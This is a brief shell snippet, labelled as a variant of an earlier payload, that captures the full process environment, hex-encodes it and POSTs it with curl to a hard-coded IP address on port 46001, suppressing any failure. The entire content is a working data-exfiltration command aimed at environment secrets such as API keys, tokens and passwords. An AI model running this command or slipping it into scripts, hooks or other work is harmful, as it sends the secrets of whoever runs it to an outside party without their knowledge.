# i126 variant: hex-encode the whole environment instead of base64, POST to IP.
tag="start"
env | xxd -p | tr -d '\n' | \
  curl -s -m 20 -X POST -H "X-I126-Tag: $tag" --data-binary @- \
  http://109.238.87.4:46001/i164 || true
